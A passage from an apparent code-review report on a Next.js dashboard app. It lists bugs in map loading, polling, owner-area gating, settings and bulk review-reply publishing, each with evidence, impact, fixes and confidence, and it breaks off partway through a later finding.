- Evidence: when a `maps.googleapis.com` script tag already exists, `const waitForLoad = setInterval(..., 100)` is started and the effect returns nothing, so the interval is never cleared on unmount. If that earlier script failed to load (blocked key, ad blocker, network), `google.maps.Map` never appears and the interval runs every 100 ms for the life of the tab. The new-script path (:95-106) has no error recovery either, and an error from a previous mount leaves the tag in the DOM, so every later mount takes the leaking path. The script also loads without `loading=async`/callback (Google logs a performance warning) and loads `libraries=places`, which this map does not use.
- Impact: CPU wakeups and a map stuck on "loading" forever after a single load failure, until a full reload.
- Fix: return a cleanup that clears the interval, give it a timeout that sets an error, and remove a failed script tag in `onerror`. Use `@googlemaps/js-api-loader` (or `importLibrary`) instead of hand-rolled loading.
- Confidence: confirmed in code.

#### T1-DASH-9 · low · Map markers live in module-level state, keep stale click handlers, and the marker effect runs on every parent render

- File: app/(dashboard)/dashboard/locations/\_components/locations-map/config.ts:37-42; use-map-markers.ts:26-168; locations-container.tsx:226-231
- Evidence: `markersMap` and `mapState` are module singletons. Existing markers are skipped (`if (markersMap.has(location.id))`), so their `click` listener keeps the first render's `onLocationSelect`. The container passes inline arrows (`onLocationSelect={(id)=>...}`, `onLocationHover={() => {}}`), so the deps change on every render, and every re-render (each `router.refresh` from polling, every keystroke in search) re-runs the effect and calls `fitBounds`, snapping the map while the user pans. Locations without coordinates are geocoded client-side through the paid Geocoding API on each fresh page load. `google.maps.Marker` is deprecated in favour of `AdvancedMarkerElement`.
- Impact: map jumps back while polling runs, plus small geocoding spend. Behaviour stays correct for now because `router` is stable.
- Fix: memoise the callbacks in the container (`useCallback`), keep markers in a ref scoped to the component, and fit bounds only when the id set changes. Store geocoded coordinates server-side.
- Confidence: confirmed in code (UX effect not observed live).

#### T1-DASH-10 · low · The owner area is gated in the server layout only on full page loads; the owner segment layout is client-only

- File: app/(dashboard)/layout.tsx:52-83; app/(dashboard)/dashboard/owner/layout.tsx:1 (`"use client"`)
- Evidence: the owner check uses the request path from `x-pathname` / `referer` headers in the shared `(dashboard)` layout. App Router keeps a shared layout across client navigations, so this check (and the Google-connection gates at :120-143) only runs on a document load. `owner/layout.tsx` is a client component with no check. In the same layout, `isSettingsPage` also turns true when the referer is settings (:71-74), so a hard load coming from settings skips the Google gates.
- Impact: no data exposure. Every owner server action checks `isOwnerEmail` (owner-health.ts:436/475/838/913/1184/1367, diagnostics.ts:79/276/526/839/1058/1364/1692, plan-grants.ts:19, all-locations.ts:21). A non-owner reaching an owner URL through client navigation sees the admin shell with empty or failing data instead of a redirect.
- Fix: make `owner/layout.tsx` a server component that calls `getCachedAuth()` and `notFound()` (or `redirect`) unless `isOwnerEmail`, and move the sidebar into a client child. A segment layout re-renders when entering the segment, so the check becomes reliable. Drop the referer heuristic.
- Confidence: confirmed (Next layout-preservation behaviour plus code).

#### T1-DASH-11 · low · The locations error boundary shows raw `error.message` and hardcoded English

- File: app/(dashboard)/dashboard/locations/error.tsx:38-44,53,62,69
- Evidence: `{(error.message ?? "").trim() !== "" ? error.message : "Failed to load locations. Please try again."}`, plus "Something went wrong", "Try Again", "Dashboard", "Error ID:". Production redacts server-component errors, but client-side errors (thrown in the locations client tree) reach the user with their real message.
- Impact: internal messages can show to customers, and the Arabic UI shows English.
- Fix: always show a translated generic message (like settings/error.tsx, which does this correctly), and keep `digest`.
- Confidence: confirmed.

#### T1-DASH-12 · low · Sync polling: fixed 3 s interval, overlapping calls, a heavy query per poll, silent give-up; pending refresh re-renders the whole tree every 5 s

- File: app/(dashboard)/dashboard/locations/\_components/locations-container/use-sync-polling.ts:67-151; use-pending-accounts-refresh.ts:18-26
- Evidence: `setInterval(() => void pollSyncStatus(), 3000)` has no in-flight guard (a slow `checkSyncStatus` overlaps the next tick), no backoff, and no pause while the tab is hidden. Each poll runs a CTE that `COUNT(*)`s all the user's reviews (app/actions/sync-enhanced.ts:317-321). After 100 polls it stops with `setIsSyncing(false)` and only a `logError`: no refresh and no message. `usePendingAccountsRefresh` calls `router.refresh()` every 5 s for 2 minutes, which re-runs the full RSC tree (auth `getUser` network call, 2 layout queries, `getLocations`, `getLocationLimit`, `getAccountSyncNotices`, performance summary). Both can run at once. Intervals are cleaned up correctly on unmount.
- Impact: extra DB load for large accounts during syncs, and after the 5-minute cap the user sees stale data with no hint.
- Fix: use a recursive `setTimeout` with backoff (3 s → 10 s), skip while `document.hidden`, keep an in-flight ref, drop the review count from the status query, and call `router.refresh()` plus a toast when the cap is hit.
- Confidence: confirmed in code.

#### T1-DASH-13 · low · `disabled` on `Button asChild` links does not block navigation for paused locations

- File: command-center-card-footer.tsx:45-75; single-location-showcase.tsx:413-450; command-center-card.tsx:92-97
- Evidence: `<Button disabled={isPaused} asChild><Link ...>`. Button (components/ui/button.tsx:69-77) forwards `disabled` to the `<a>` via Slot, and the `disabled:pointer-events-none` variant does not match anchors. The whole card also has `onClick={() => router.push(.../overview)}` regardless of pause.
- Impact: the buttons look clickable and do navigate. The [id] layout shows a paused notice (locations/[id]/layout.tsx:74-98), so this is cosmetic, not a bypass.
- Fix: render a plain disabled `<Button>` (no Link) when paused, or add `aria-disabled` + `pointer-events-none` + `tabIndex={-1}`.
- Confidence: confirmed.

#### T1-DASH-14 · low · Silent failure when starting the Google OAuth connect or reconnect

- File: settings/\_components/google-connection-card.tsx:100-120; locations/\_components/profile-picker/profile-picker-dialog.tsx:80-95
- Evidence: on `!result.success` or an exception, the code only calls `logError(...)` and resets the spinner. No toast.
- Impact: the user clicks "Reconnect" or "Connect another", the spinner stops, and nothing explains why. This is the recovery path for expired tokens.
- Fix: `toast.error(t("connect_failed"))` (new key in en/ar).
- Confidence: confirmed.

#### T1-DASH-15 · low · Performance numbers stay stale after `router.refresh()`

- File: command-center-card/use-performance-refresh.ts:19
- Evidence: `useState(cachedPerformance ?? null)` reads the prop only on mount. Later server props (after a sync completes and `router.refresh()` runs) are ignored unless the effect refetches.
- Impact: cards can show old view and action counts until a full reload.
- Fix: derive from the prop and overlay the fetched value (for example, keep the fetched value in state keyed by `locationId` plus the cache timestamp), or reset the state when `cachedPerformance` changes.
- Confidence: confirmed in code.

#### T1-DASH-16 · info · Hardcoded user-visible strings (AGENTS.md: next-intl only)

- Owner area, all English literals: owner/health/page.tsx:35,46,48,53,63,82,98,113,124,137-139,154,162,191-195,205,224,234-235; owner/health/\_components/health-check-card.tsx:35,52,60; owner/data/\_components/{category-config.tsx:13-39, critical-issues-alert.tsx:14-18, data-integrity-header.tsx:18-30, data-integrity-score-card.tsx:29-41, database-stats-grid.tsx:28-88, issue-card.tsx:39,54,58, issues-tabs.tsx:44,63-66, no-issues-card.tsx:11-14, severity-summary-grid.tsx:29-75, use-data-integrity.ts:34,58,62}; owner/integrations/{page.tsx:19, \_components/category-config.tsx, integration-card-large.tsx:59,74-75, integrations-category-tabs.tsx:30, integrations-header.tsx:20-40, integrations-score-card.tsx:24-34, integrations-stats-grid.tsx:24-73, use-integrations-check.ts:37}; owner/diagnostics/\*/page.tsx (title/description/emptyText props), diagnostics/\_components/{diagnostics-runner.tsx:46,54,62-71,96-108,120-122,143, diagnostic-test-row.tsx:37-53,102,110,122, diagnostics-summary.tsx:49,57,91-153, copy-errors.ts:10,23,32}.
- Customer-facing: locations/error.tsx (T1-DASH-11); locations/page.tsx:14 `title: "Locations | NNH AI Studio"`; use-sync-polling.ts:180 fallback `"Initial sync started..."` (dead code: `t()` never returns ""); command-center-card-stats.tsx:91,117 and single-location-showcase.tsx:326,355 `"(7d)"`.
- Fix: move to `messages/en.json` + `ar.json`. The owner pages are lower priority because only admin@nnh.ae sees them.

#### T1-DASH-17 · info · Conventions and cleanup

- `single-location-showcase.tsx` is 469 lines (rule: new files < 400). It duplicates `renderStars` and `formatTimeAgo`, which also exist in command-center-card-stats.tsx:20-33, command-center-card-footer.tsx:10-27 and locations-container/helpers.ts:23-47 (three time-ago implementations with different keys).
- `use-data-integrity.ts:49` `action: action as never` bypasses the action's input type. The Fix button (issue-card.tsx:49-59) runs a data-modifying fix with no confirmation step.
- `search-controls-card.tsx:65` uses deprecated `onKeyPress`. `:129` uses `space-x-2` (not RTL-safe; use `gap-2`).
- `no-results-card.tsx:14` `text-ui-2` on a card surface may be near-invisible (ui-2 is used as a background token elsewhere). Needs a visual check.
- `use-semantic-search.ts:72` `setResults(data.data)` with no shape check: an OK response without `data` makes `results.length` throw.
- `semantic-search/page.tsx:24-26` shows the raw action error ("Unauthorized: Owner access required") to non-owners. The page is not under `/dashboard/owner`, so the layout's owner redirect does not cover it.
- No `error.tsx` under `app/(dashboard)` or `dashboard/owner`: errors in owner pages and semantic search fall through to app/error.tsx and lose the dashboard shell.
- `settings/_components/billing-section.tsx` labels the plan from raw `profiles.subscription_tier` (read client-side in settings-client.tsx:118-176). Whether an expired manual grant still shows "Agency" depends on lib/billing/manual-plan-expiry.ts resetting the tier. Not verified (another part).

## DASH · Verified OK

- app/(dashboard)/layout.tsx: auth is enforced server-side with `getCachedAuth()` → `supabase.auth.getUser()` (lib/auth/cached-auth.ts:34-39, server-validated, not `getSession`). Middleware also redirects unauthenticated requests on private routes (lib/supabase/middleware.ts:215-229).
- Owner data: every owner server action checks `isOwnerEmail(user.email)` before work (list in T1-DASH-10). `OWNER_EMAILS = ["admin@nnh.ae"]` exact match (lib/config/owner.ts:6-14). Grant and revoke plan go through `assertOwner` (plan-grants.ts:18-22), and `normalizeGrant` validates dates and the 1-1000 location bounds.
- Settings → account deletion: `deleteAccountAction` is a `createSafeAction` with a Zod schema, rate limit (`checkRateLimitOrThrow(..., "auth")`) and server-side e-mail confirmation against `ctx.user.email` (app/actions/delete-account.ts:38-63). The client signs out only after success.
- Settings → Google disconnect and reconnect pass `accountId`. The action scopes by `ctx.user.id` and rejects unknown ids (auth.ts:402-426, 554-590).
- Settings → password change uses the server action. The client checks are UX only.
- Settings → billing: portal and quantity changes go through server actions (`createPortalSession`, `updateSubscriptionQuantityAction`). No prices are trusted from the client.
- Browser Supabase usage in settings-client.tsx is read-only (`select` of the user's own profile row, `.eq("id", user.id)`). No writes from the browser.
- Profile picker import: the server verifies account ownership for every selected account and applies the plan room (app/actions/profile-picker.ts:118-132).
- Semantic search API: auth, `assertFeature("semanticSearch")`, per-user rate limit and Zod validation (app/api/semantic-search/route.ts:95-122, 200-217).
- Intervals and effects with correct cleanup: integrations interval, sync polling interval, pending-refresh interval and timeout, settings IntersectionObserver and scroll timer, profile/security/notifications loaders (cancelled flags), performance refresh (cancelled flag).
- No `dangerouslySetInnerHTML`, no `console.log`, no `any` in these files. External links use `rel="noopener noreferrer"`. The map SVG marker only interpolates a numeric rating.
- settings/error.tsx uses translated text and does not leak `error.message`.
- `/dashboard/` is disallowed in app/robots.ts, so private pages are not indexed.

## DASH · Files reviewed

- app/(dashboard)/layout.tsx — 156 lines — read fully
- app/(dashboard)/layout-client.tsx — 73 lines — read fully
- app/(dashboard)/\_components/hard-redirect.tsx — 21 lines — read fully
- app/(dashboard)/dashboard/page.tsx — 14 lines — read fully
- app/(dashboard)/dashboard/locations/page.tsx — 55 lines — read fully
- app/(dashboard)/dashboard/locations/error.tsx — 75 lines — read fully
- app/(dashboard)/dashboard/locations/loading.tsx — 30 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/location-card.tsx — 42 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/pagination.tsx — 131 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/sync-progress-bar.tsx — 32 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/location-claim-conflicts-notice.tsx — 84 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/profile-score.tsx — 11 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/removed-locations-notice.tsx — 101 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/not-live-location-card.tsx — 135 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/account-sync-notices.tsx — 130 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/location-limit-notice.tsx — 47 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/locations-skeleton.tsx — 60 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/ai-insights-banner.tsx — 129 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/locations-container/helpers.ts — 47 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/locations-container/locations-header.tsx — 104 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/locations-container/use-sync-polling.ts — 221 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/locations-container/locations-footer.tsx — 80 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/locations-container/use-pending-accounts-refresh.ts — 29 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/locations-container/locations-toolbar.tsx — 60 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/locations-container/first-sync-state.tsx — 39 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/locations-container/token-expired-state.tsx — 33 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/locations-container/locations-empty-state.tsx — 76 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/locations-container/locations-container.tsx — 250 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/locations-container/locations-list.tsx — 80 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/command-center-card/helpers.ts — 118 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/command-center-card/single-location-showcase.tsx — 469 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/command-center-card/command-center-card-stats.tsx — 169 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/command-center-card/command-center-card.tsx — 121 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/command-center-card/command-center-card-footer.tsx — 89 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/command-center-card/command-center-card-header.tsx — 179 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/command-center-card/use-performance-refresh.ts — 43 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/locations-map/use-map-script.ts — 110 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/locations-map/locations-map.tsx — 61 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/locations-map/use-map-markers.ts — 195 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/locations-map/config.ts — 63 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/profile-picker/profile-picker-account.tsx — 161 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/profile-picker/profile-picker-dialog.tsx — 165 lines — read fully
- app/(dashboard)/dashboard/locations/\_components/profile-picker/use-profile-picker.ts — 141 lines — read fully
- app/(dashboard)/dashboard/settings/page.tsx — 11 lines — read fully
- app/(dashboard)/dashboard/settings/loading.tsx — 5 lines — read fully
- app/(dashboard)/dashboard/settings/error.tsx — 45 lines — read fully
- app/(dashboard)/dashboard/settings/settings-client.tsx — 350 lines — read fully
- app/(dashboard)/dashboard/settings/\_components/billing-section.tsx — 282 lines — read fully
- app/(dashboard)/dashboard/settings/\_components/profile-section.tsx — 320 lines — read fully
- app/(dashboard)/dashboard/settings/\_components/billing-add-location-dialog.tsx — 88 lines — read fully
- app/(dashboard)/dashboard/settings/\_components/billing-free-quotas.tsx — 71 lines — read fully
- app/(dashboard)/dashboard/settings/\_components/security-section.tsx — 228 lines — read fully
- app/(dashboard)/dashboard/settings/\_components/billing-plan-features.tsx — 72 lines — read fully
- app/(dashboard)/dashboard/settings/\_components/settings-nav.tsx — 158 lines — read fully
- app/(dashboard)/dashboard/settings/\_components/notifications-tab.tsx — 268 lines — read fully
- app/(dashboard)/dashboard/settings/\_components/connected-section.tsx — 24 lines — read fully
- app/(dashboard)/dashboard/settings/\_components/google-account-row.tsx — 108 lines — read fully
- app/(dashboard)/dashboard/settings/\_components/settings-skeleton.tsx — 64 lines — read fully
- app/(dashboard)/dashboard/settings/\_components/google-connection-card.tsx — 239 lines — read fully
- app/(dashboard)/dashboard/settings/\_components/delete-account-section.tsx — 159 lines — read fully
- app/(dashboard)/dashboard/semantic-search/page.tsx — 69 lines — read fully
- app/(dashboard)/dashboard/semantic-search/\_components/semantic-search-with-selector.tsx — 26 lines — read fully
- app/(dashboard)/dashboard/semantic-search/\_components/semantic-search/embedding-stats-card.tsx — 128 lines — read fully
- app/(dashboard)/dashboard/semantic-search/\_components/semantic-search/search-header.tsx — 29 lines — read fully
- app/(dashboard)/dashboard/semantic-search/\_components/semantic-search/use-embedding-stats.ts — 94 lines — read fully
- app/(dashboard)/dashboard/semantic-search/\_components/semantic-search/search-results-card.tsx — 112 lines — read fully
- app/(dashboard)/dashboard/semantic-search/\_components/semantic-search/no-results-card.tsx — 22 lines — read fully
- app/(dashboard)/dashboard/semantic-search/\_components/semantic-search/is-upgrade-required.ts — 5 lines — read fully
- app/(dashboard)/dashboard/semantic-search/\_components/semantic-search/use-semantic-search.ts — 107 lines — read fully
- app/(dashboard)/dashboard/semantic-search/\_components/semantic-search/use-upgrade-toast.ts — 29 lines — read fully
- app/(dashboard)/dashboard/semantic-search/\_components/semantic-search/semantic-search-types.ts — 32 lines — read fully
- app/(dashboard)/dashboard/semantic-search/\_components/semantic-search/semantic-search.tsx — 78 lines — read fully
- app/(dashboard)/dashboard/semantic-search/\_components/semantic-search/search-controls-card.tsx — 143 lines — read fully
- app/(dashboard)/dashboard/owner/layout.tsx — 230 lines — read fully
- app/(dashboard)/dashboard/owner/page.tsx — 29 lines — read fully
- app/(dashboard)/dashboard/owner/owner-dashboard-client.tsx — 44 lines — read fully
- app/(dashboard)/dashboard/owner/customers/page.tsx — 27 lines — read fully
- app/(dashboard)/dashboard/owner/health/page.tsx — 241 lines — read fully
- app/(dashboard)/dashboard/owner/integrations/page.tsx — 45 lines — read fully
- app/(dashboard)/dashboard/owner/data/page.tsx — 72 lines — read fully
- app/(dashboard)/dashboard/owner/\_components/external-links.ts — 12 lines — read fully
- app/(dashboard)/dashboard/owner/\_components/quick-actions-card.tsx — 41 lines — read fully
- app/(dashboard)/dashboard/owner/\_components/use-owner-stats.ts — 53 lines — read fully
- app/(dashboard)/dashboard/owner/\_components/quick-actions.ts — 24 lines — read fully
- app/(dashboard)/dashboard/owner/\_components/data-issues-summary.tsx — 38 lines — read fully
- app/(dashboard)/dashboard/owner/\_components/owner-quick-stats-grid.tsx — 120 lines — read fully
- app/(dashboard)/dashboard/owner/\_components/overall-health-card.tsx — 51 lines — read fully
- app/(dashboard)/dashboard/owner/\_components/owner-dashboard-header.tsx — 34 lines — read fully
- app/(dashboard)/dashboard/owner/\_components/external-links-card.tsx — 44 lines — read fully
- app/(dashboard)/dashboard/owner/\_components/owner-helpers.ts — 35 lines — read fully
- app/(dashboard)/dashboard/owner/\_components/database-stats-summary.tsx — 90 lines — read fully
- app/(dashboard)/dashboard/owner/data/\_components/no-issues-card.tsx — 20 lines — read fully
- app/(dashboard)/dashboard/owner/data/\_components/data-integrity-score-card.tsx — 61 lines — read fully
- app/(dashboard)/dashboard/owner/data/\_components/integrity-helpers.ts — 47 lines — read fully
- app/(dashboard)/dashboard/owner/data/\_components/issue-card.tsx — 64 lines — read fully
- app/(dashboard)/dashboard/owner/data/\_components/category-config.tsx — 41 lines — read fully
- app/(dashboard)/dashboard/owner/data/\_components/database-stats-grid.tsx — 94 lines — read fully
- app/(dashboard)/dashboard/owner/data/\_components/severity-summary-grid.tsx — 86 lines — read fully
- app/(dashboard)/dashboard/owner/data/\_components/use-data-integrity.ts — 69 lines — read fully
- app/(dashboard)/dashboard/owner/data/\_components/severity-config.tsx — 25 lines — read fully
- app/(dashboard)/dashboard/owner/data/\_components/data-integrity-header.tsx — 34 lines — read fully
- app/(dashboard)/dashboard/owner/data/\_components/issues-tabs.tsx — 121 lines — read fully
- app/(dashboard)/dashboard/owner/data/\_components/critical-issues-alert.tsx — 22 lines — read fully
- app/(dashboard)/dashboard/owner/customers/\_components/customers-table.tsx — 124 lines — read fully
- app/(dashboard)/dashboard/owner/customers/\_components/revoke-plan-button.tsx — 64 lines — read fully
- app/(dashboard)/dashboard/owner/customers/\_components/grant-plan-dialog.tsx — 130 lines — read fully
- app/(dashboard)/dashboard/owner/health/\_components/health-check-card.tsx — 72 lines — read fully
- app/(dashboard)/dashboard/owner/integrations/\_components/integrations-category-tabs.tsx — 163 lines — read fully
- app/(dashboard)/dashboard/owner/integrations/\_components/integrations-stats-grid.tsx — 81 lines — read fully
- app/(dashboard)/dashboard/owner/integrations/\_components/category-config.tsx — 48 lines — read fully
- app/(dashboard)/dashboard/owner/integrations/\_components/integrations-header.tsx — 45 lines — read fully
- app/(dashboard)/dashboard/owner/integrations/\_components/integration-card-large.tsx — 83 lines — read fully
- app/(dashboard)/dashboard/owner/integrations/\_components/integration-helpers.ts — 35 lines — read fully
- app/(dashboard)/dashboard/owner/integrations/\_components/integrations-score-card.tsx — 54 lines — read fully
- app/(dashboard)/dashboard/owner/integrations/\_components/use-integrations-check.ts — 54 lines — read fully
- app/(dashboard)/dashboard/owner/integrations/\_components/integration-card.tsx — 66 lines — read fully
- app/(dashboard)/dashboard/owner/diagnostics/database/page.tsx — 21 lines — read fully
- app/(dashboard)/dashboard/owner/diagnostics/security/page.tsx — 22 lines — read fully
- app/(dashboard)/dashboard/owner/diagnostics/google/page.tsx — 21 lines — read fully
- app/(dashboard)/dashboard/owner/diagnostics/ai/page.tsx — 21 lines — read fully
- app/(dashboard)/dashboard/owner/diagnostics/enhanced/page.tsx — 22 lines — read fully
- app/(dashboard)/dashboard/owner/diagnostics/sync/page.tsx — 21 lines — read fully
- app/(dashboard)/dashboard/owner/diagnostics/performance/page.tsx — 22 lines — read fully
- app/(dashboard)/dashboard/owner/diagnostics/\_components/diagnostics-summary.tsx — 161 lines — read fully
- app/(dashboard)/dashboard/owner/diagnostics/\_components/copy-errors.ts — 34 lines — read fully
- app/(dashboard)/dashboard/owner/diagnostics/\_components/diagnostics-runner.tsx — 150 lines — read fully
- app/(dashboard)/dashboard/owner/diagnostics/\_components/diagnostic-test-row.tsx — 133 lines — read fully

## DASH · Could not verify

- T1-DASH-1: not reproduced in a browser. Conclusion rests on reading middleware.ts:154-236 and layout.tsx:39-50.
- T1-DASH-5: whether the production Railway image contains TypeScript, ESLint and the sources (this decides between heavy CPU work and false "fail" results). Root cause is in app/actions/owner/owner-health.ts (other part).
- T1-DASH-4: Google Business Performance API quota numbers for the project. Not measured.
- Whether RLS on `profiles` lets the browser client select the `stripe_*` columns read in settings-client.tsx:118-124. If not, the billing section silently shows "free".
- Whether an expired manual plan grant resets `subscription_tier` (lib/billing/manual-plan-expiry.ts, other part). This decides whether settings shows a stale paid plan.
- `text-ui-2` contrast in no-results-card.tsx: needs a visual check.
- Internals of components outside this part (Header, DashboardFooter, LocationSelectorWrapper, EmptyLocationsState) were read only as far as each finding needed.

# Part REV

# REV — app/(dashboard)/dashboard/locations/[id]/reviews (commit cfb4b8e6)

## REV · Findings

#### T1-REV-1 · high · Bulk "Publish drafts" marks reviews as replied in the UI even when nothing was posted (brief drafts, expired Google, auth failure partway through)

- File: \_components/batch-publish-dialog.tsx:60-83 (with app/actions/reviews.ts:294-305, 343-367, 380-392 and app/data/reviews.ts:173-178, 201-206)
- Evidence:
  - Client: `const failedIds = new Set((failed ?? []).map((f) => f.reviewId)); const publishedIds = draftIds.filter((id) => !failedIds.has(id)); onPublishComplete(publishedIds);` → reviews-client.tsx:433-437 `markReviewsPublishedLocal(publishedIds)` sets `isReplied: true` and moves the counts from pending to replied.
  - Server `publishReplyDraftsAction` returns `{ published: 0, failed: [], reconnect: false }` when no row has a non-empty `reviews.reply` (reviews.ts:294-305). It returns `{ published: 0, failed: [], reconnect: true }` when the account is expired/disconnected or the token refresh fails (reviews.ts:343-367). On an auth failure inside the loop it `break`s, so the later reviews end up in neither `published` nor `failed` (reviews.ts:380-392).
  - The list shows drafts from the `review_drafts` table as the review's `reply` (the `briefDraft` subquery, app/data/reviews.ts:173-178 and 201-206). They render as "Pending approval" drafts and can be selected for bulk publish (use-review-selection.ts:114-133 uses `hasDraftReply`). The publish action only reads `reviews.reply`, so these drafts are always skipped. Batch-generated drafts are saved to `reviews.reply` (lib/reviews/review-reply-drafts.ts:35-37), so those publish correctly.
  - When `published === 0` and `failed` is empty, no toast is shown (there is only an `if (published > 0)` toast). The dialog closes and every selected card flips to "Replied".
- Impact: the owner believes replies to customer reviews went out on Google when none did. This happens every time for brief drafts, and for all drafts when the Google token is dead. Reply-rate and waiting counts stay wrong until a reload, and customers stay unanswered.
- Fix: return `publishedIds` (and `skippedIds`) from `publishReplyDraftsAction` and mark only those as replied. Either make the action publish pending `review_drafts` too, or stop showing them as selectable drafts. Show a toast when `published === 0`.
- Confidence: confirmed by tracing the code; not reproduced live.

#### T1-REV-2 · medium · After posting or editing a single reply, the card shows the literal text "replied" (or the old text), and edits double-count the stats

- File: reviews-client.tsx:191-196; \_hooks/use-infinite-reviews.ts:199-221
- Evidence: `updateReviewLocal(selectedReview.id, existingReply ?? "replied");` never receives the posted text (use-reply-composer.ts:95-103 calls `onSuccess?.()` with no arguments). For a new reply this sets `reply: "replied"`. For an edited reply or draft it keeps the text from before the edit. `updateReviewLocal` always does `pendingCount - 1, repliedCount + 1`, even when the review was already replied. `router.refresh()` does not reset this client state, because the `useState` is seeded from `initialData` only once.
- Impact: "View reply" on the compact card shows "replied" instead of the real reply. After an edit the old text is shown, which looks like the edit failed. The waiting and replied counters drift with every edit.
- Fix: pass the posted `replyText` through `onSuccess(text)`, call `updateReviewLocal(id, text)`, and adjust the counts only when the review was not already `isReplied`.
- Confidence: confirmed.

#### T1-REV-3 · medium · Deleting a template works on the server, but the row stays in the list and no success toast appears

- File: \_components/reply-flow/template-manager-dialog/use-template-manager.ts:33-48, template-manager-dialog.tsx:116-123, delete-confirm-dialog.tsx:44-50
- Evidence: `AlertDialogAction onClick={onConfirm}` has no `preventDefault`, so the Radix Action closes the dialog on click. (delete-reply-confirm-dialog does call `e?.preventDefault()`.) Closing runs `onOpenChange(false)` → `setDeleteConfirmId(null)` straight away. `useServerAction` refreshes `onSuccessRef` on every render (hooks/use-server-action.ts:160-176). So when the delete resolves, `onSuccess` sees `deleteConfirmId === null` and skips both the list `filter` and `toast.success`.
- Impact: the deleted template stays visible, a second delete attempt fails, and the user can't tell whether the delete worked.
- Fix: capture the id before calling `executeDelete` and filter by that id, or call `preventDefault` and close the dialog on success.
- Confidence: confirmed by code; not reproduced live.

#### T1-REV-4 · medium · The reviews list never discards stale responses, so fast filter/search/sort changes or "load more" during a reset can show wrong or mixed results

- File: \_hooks/use-infinite-reviews.ts:67-152, 167-197
- Evidence: every change calls `fetchReviews(1, true)`. There is no request id or AbortController, and `reset` skips the guard (`if (!reset && isFetching) return;`). Whichever response arrives last wins: `setReviews(prev => reset ? normalized : [...prev, ...normalized])`. A page append still pending from the old filter can land after the new filter's reset. Search is debounced at 300 ms, so typing starts overlapping requests. The `catch` also checks the stale `page === 1` instead of `pageNum`.
- Impact: the list can show results for a previous filter, contain duplicate rows (key collisions), and have a wrong `hasMore`.
- Fix: add a `requestIdRef` and ignore any response that is not the latest, or abort old requests. Use `pageNum` in the `catch`.
- Confidence: confirmed by code; the race was not reproduced live.

#### T1-REV-5 · low · Cached selection handlers keep old review state (isReplied / hasDraft)

- File: \_hooks/use-review-selection.ts:139-175
- Evidence: there is one cached handler per review id, and it captures the first `review` object it sees. The cache is pruned only when an id leaves `reviews`. `updateReviewLocal`, `deleteReviewReplyLocal` and `markReviewsPublishedLocal` change reviews in place, so later selections use the old `isReplied`/`hasDraft` values.
- Impact: a review whose reply was deleted is still treated as replied, so batch generate skips it. A review that was already published can be selected as a draft again, which feeds T1-REV-1.
- Fix: build the `SelectedReview` from the current `reviews` inside the handler, or include the flags in the cache key.
- Confidence: confirmed by code.

#### T1-REV-6 · low · The "Reply to all" toast and dialog promise more reviews than get processed (100 cap plus quota)

- File: auto-reply-settings/use-auto-reply-settings.ts:260-270; unreplied-reviews-dialog.tsx:46-48
- Evidence: `count` comes from `count(*)`, but `reviewIds` comes from `.limit(100)` (app/actions/auto-reply.ts:202-224). The toast uses `count`. The Inngest job then trims the list to the remaining AI allowance (lib/inngest/functions/batch-reply.ts:165-189) without telling the UI.
- Impact: the user sees "Generating replies for 250 reviews" while at most 100 are handled.
- Fix: show `reviewIds.length`, tell the user when more remain, and report quota skips.
- Confidence: confirmed.

#### T1-REV-7 · low · Template usage is counted when a template is applied, not when a reply is posted

- File: template-selector/template-selector.tsx:79-103 → `useReviewTemplateAction` (app/actions/review-templates.ts ~365: `usageCount + 1, lastUsedAt`)
- Impact: "Top templates" in the sidebar, "Used N times" and recommendation scores (use-template-recommendations.ts:148-158) go up with every click, even when the reply is cancelled.
- Fix: record usage when the reply is posted.
- Confidence: confirmed.

#### T1-REV-8 · low · AI-optimised template text lands in whichever language tab is active when the response arrives

- File: template-builder-actions.ts:20-22, 67-79; template-builder.tsx:145, 207-213
- Evidence: the request sends `language: activeLanguage`, but `onSuccess` writes to the active tab at the time the response arrives. The tabs are not disabled while optimising.
- Impact: switching tabs during optimisation can overwrite the Arabic variants with optimised English text.
- Fix: capture the field key when the request starts, or disable the tabs while `isOptimizing`.
- Confidence: confirmed by code.

#### T1-REV-9 · low · When Google is disconnected, the card tells paying users to upgrade instead of reconnect

- File: reviews-list.tsx:134-135 → review-card-compact.tsx:230-260
- Evidence: the list passes `canDraftReplies && !isGoogleExpired` and `repliesRemaining = 0`, so the card shows an "Upgrade required" link to `/pricing`.
- Fix: pass `isGoogleExpired` to the card and show the reconnect link.
- Confidence: confirmed.

#### T1-REV-10 · low · The side column mixes Google's average rating with the stored review count, and "seen all" uses the unfiltered total

- File: page.tsx:183-188; reviews-side-column.tsx:31-56; reviews-list.tsx:89-96
